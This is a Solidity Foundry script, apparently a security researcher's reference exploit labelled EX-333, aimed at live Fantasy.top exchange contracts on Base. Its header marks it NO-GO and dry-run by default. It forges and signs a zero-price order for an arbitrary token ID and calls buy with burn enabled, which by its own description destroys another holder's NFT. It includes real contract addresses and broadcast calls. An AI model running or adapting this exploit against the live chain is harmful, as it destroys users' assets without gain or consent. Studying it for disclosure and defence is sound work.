// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IExchange {
    struct Order {
        address trader;
        uint8 side;
        address collection;
        uint256 tokenId;
        address paymentToken;
        uint256 price;
        uint256 expirationTime;
        bytes32 merkleRoot;
        uint256 salt;
    }
    function buy(Order calldata sellOrder, bytes calldata sellerSignature, bool burnAfterPurchase) external payable;
    function cancelledOrFilled(bytes32 orderHash) external view returns (bool);
    function domainSeparator() external view returns (bytes32);
    function whitelistedCollections(address) external view returns (bool);
}

interface IERC721 {
    function ownerOf(uint256 tokenId) external view returns (address);
    function balanceOf(address owner) external view returns (uint256);
}

interface IExecutionDelegate {
    function paused() external view returns (bool);
    function contracts(address) external view returns (bool);
}

/**
 * EX-333 Fantasy.top arbitrary NFT burn (Base 8453) -- NO-GO (destructive griefing only; zero attacker gain).
 * Guarded reference script. Dry-run by default (no --broadcast). Broadcast requires PRIVATE_KEY and explicit
 * CONFIRM_BROADCAST gate in run.sh. Never broadcast without reviewing the NO-GO verdict in ../REPORT.md.
 */
contract Execute {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant EXCHANGE = 0x944477131278F358285e1750c278342BE42DEc35;
    address constant EXECUTION_DELEGATE = 0xEDf7FEd543af7925Aa6417b2e0C91Ba35d64f103;
    address constant FANTASY_CARDS = 0x806aB8Efb6b0Db382A76972AD97Fa830EEd1274E;

    bytes32 constant EXCHANGE_RUNTIME_KECCAK = 0xacfd71fad5ba762fa895ba4a07d3c5b63f1ea0d38204854ef751c84aaac82ad6;
    bytes32 constant DELEGATE_RUNTIME_KECCAK = 0x7593335474af56be37233fc14dc174e8d64e955acd397889452c5adffa4c98a0;
    bytes32 constant CARDS_RUNTIME_KECCAK = 0x2559960c23eb27af7a368f602a722c3b8d8c75c1db3516fd37845e5af178d8e0;

    bytes32 constant ORDER_TYPEHASH =
        keccak256("Order(address trader,uint8 side,address collection,uint256 tokenId,address paymentToken,uint256 price,uint256 expirationTime,bytes32 merkleRoot,uint256 salt)");

    event Preflight(address attacker, uint256 tokenId, address currentOwner, address victimOwner, uint256 expirationTime, bytes32 orderHash, bool simulatedBroadcast);

    function run() external {
        require(block.chainid == 8453, "ABORT: wrong chain id (expected Base 8453)");
        require(keccak256(EXCHANGE.code) == EXCHANGE_RUNTIME_KECCAK, "ABORT: Exchange codehash changed");
        require(keccak256(EXECUTION_DELEGATE.code) == DELEGATE_RUNTIME_KECCAK, "ABORT: ExecutionDelegate codehash changed");
        require(keccak256(FANTASY_CARDS.code) == CARDS_RUNTIME_KECCAK, "ABORT: FantasyCards codehash changed");
        require(!IExecutionDelegate(EXECUTION_DELEGATE).paused(), "ABORT: ExecutionDelegate paused");
        require(IExecutionDelegate(EXECUTION_DELEGATE).contracts(EXCHANGE), "ABORT: Exchange not approved contract");
        require(IExchange(EXCHANGE).whitelistedCollections(FANTASY_CARDS), "ABORT: FantasyCards not whitelisted");

        // Dry-run default key 1 is simulation-only and NOT a funded secret. Real broadcast uses PRIVATE_KEY.
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(1));
        uint256 tokenId = vm.envOr("TOKEN_ID", uint256(759342));
        uint256 salt = vm.envOr("ORDER_SALT", uint256(310001));
        address attacker = vm.addr(pk);
        address currentOwner = IERC721(FANTASY_CARDS).ownerOf(tokenId);
        require(currentOwner != address(0), "ABORT: token does not exist");

        IExchange.Order memory o = IExchange.Order({
            trader: attacker,
            side: 1,
            collection: FANTASY_CARDS,
            tokenId: tokenId,
            paymentToken: address(0),
            price: 0,
            expirationTime: block.timestamp + vm.envOr("ORDER_TTL", uint256(1 days)),
            merkleRoot: bytes32(0),
            salt: salt
        });
        bytes32 oh = keccak256(abi.encode(ORDER_TYPEHASH, o.trader, o.side, o.collection, o.tokenId, o.paymentToken, o.price, o.expirationTime, o.merkleRoot, o.salt));
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", IExchange(EXCHANGE).domainSeparator(), oh));
        require(!IExchange(EXCHANGE).cancelledOrFilled(oh), "ABORT: order hash already filled/cancelled");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        emit Preflight(attacker, tokenId, currentOwner, currentOwner, o.expirationTime, oh, false);
        vm.startBroadcast(pk);
        IExchange(EXCHANGE).buy(o, sig, true);
        vm.stopBroadcast();
    }
}
